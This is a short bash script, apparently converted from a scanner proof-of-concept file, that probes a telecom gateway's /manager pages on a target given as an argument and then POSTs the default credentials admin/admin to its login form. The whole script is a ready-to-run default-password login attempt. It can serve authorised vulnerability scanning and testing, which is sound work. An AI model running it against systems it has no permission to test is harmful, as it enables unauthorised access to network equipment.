#!/bin/bash
# Converted from pocs\telecom-gateway-default-password.yml


echo "Using ./bin/httpie.exe to run rule r0..."
./bin/httpie.exe GET "$1/manager/index.php"

echo "Using ./bin/httpie.exe to run rule r1..."
./bin/httpie.exe POST "$1/manager/login.php" "Name=admin&Pass=admin"
